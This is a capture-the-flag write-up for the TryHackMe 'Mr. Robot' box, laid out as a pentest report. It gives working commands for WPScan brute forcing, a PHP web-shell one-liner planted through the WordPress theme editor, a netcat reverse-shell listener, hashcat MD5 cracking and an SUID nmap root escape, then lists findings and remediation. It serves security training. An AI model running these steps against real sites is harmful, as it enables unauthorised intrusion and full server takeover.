# Mr. Robot CTF — TryHackMe

**Category:** WordPress Exploitation / Linux Privesc | **Difficulty:** Medium | **Type:** CTF Challenge

---

## 1. Executive Summary

Based on the *Mr. Robot* TV series, this box hosts a WordPress instance vulnerable to credential brute forcing, chained to plugin-based RCE, and a Linux privilege escalation path via a `nmap` SUID misconfiguration. Three keys are hidden at increasing privilege tiers.

**Overall risk: Critical** — weak WordPress admin credentials chained directly to root.

## 2. Scope & Methodology
- Web/CMS enumeration
- Custom wordlist generation from OSINT content
- WPScan brute force
- Theme editor RCE
- Reverse shell stabilization and Linux privesc

## 3. Technical Walkthrough

### Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
```
Ports 80/443 (WordPress) — SSH is typically closed/absent on this box, forcing a fully web-based foothold.

### Key 1 & Wordlist
```bash
curl http://<TARGET_IP>/robots.txt
```
Discloses `key-1-of-3.txt` and `fsocity.dic` — a large, redundant candidate wordlist for the site's login.

```bash
sort -u fsocity.dic -o fsocity_unique.dic
```

### Credential Brute Force
```bash
wpscan --url http://<TARGET_IP> --enumerate u
```
Confirms the `elliot` username via WordPress user enumeration.
```bash
wpscan --url http://<TARGET_IP> -U elliot -P fsocity_unique.dic
```
Yields valid WordPress admin credentials.

### Gaining Access — Theme Editor RCE
Logged in as admin, WordPress's built-in theme file editor allows arbitrary PHP write access to an active theme's `404.php` (or similar):
```php
<?php system($_GET['cmd']); ?>
```
Saving triggers the payload on request:
```bash
curl "http://<TARGET_IP>/wp-content/themes/twentyfifteen/404.php?cmd=id"
```
Upgrade to a reverse shell (e.g. pentestmonkey PHP reverse shell payload) and catch it:
```bash
nc -lvnp 4444
```
Stabilize:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Key 2
```bash
find / -iname "key-2*" 2>/dev/null
cat /home/robot/key-2-of-3.txt   # permission denied as www-data
```
A `password.raw-md5` file in `robot`'s home directory contains an MD5 hash — cracked offline:
```bash
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
su robot
cat key-2-of-3.txt
```

### Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
`nmap` is SUID and an old enough version to support interactive scripting mode:
```
nmap --interactive
!sh
```
(GTFOBins-documented technique for legacy `nmap` builds with `--interactive`.) Yields a root shell.

```bash
cat /root/key-3-of-3.txt
```

## 4. Findings

| # | Finding | Severity | CVSS 3.1 (approx.) |
|---|---|---|---|
| F1 | Sensitive files (`robots.txt`) disclosing internal wordlist and key files | Medium | 5.3 |
| F2 | WordPress username enumeration enabled | Low | 4.3 |
| F3 | Weak admin credentials, dictionary-crackable | High | 8.1 |
| F4 | Theme editor exposes arbitrary PHP write (by design, but unrestricted for any admin) | Critical | 9.1 |
| F5 | Weakly-hashed local credential (raw MD5) readable by low-priv user | High | 7.5 |
| F6 | SUID `nmap` with legacy interactive shell escape | Critical | 8.4 |

## 5. Remediation
1. Remove sensitive artifacts from web-accessible/robots-referenced paths.
2. Disable WordPress user enumeration (`?author=` and REST endpoints) and the built-in theme/plugin file editor in production (`DISALLOW_FILE_EDIT` in `wp-config.php`).
3. Enforce strong, unique WP admin credentials + 2FA + login rate limiting (e.g. WPScan-resistant plugins).
4. Never store password hashes readable by non-owning users; use modern KDFs.
5. Remove the SUID bit from `nmap` and other multipurpose binaries; audit `find / -perm -4000` regularly.

## 6. Skills Demonstrated
Wordlist curation from disclosed artifacts, WPScan brute forcing, WordPress theme-editor RCE, offline hash cracking, GTFOBins-driven SUID privesc.
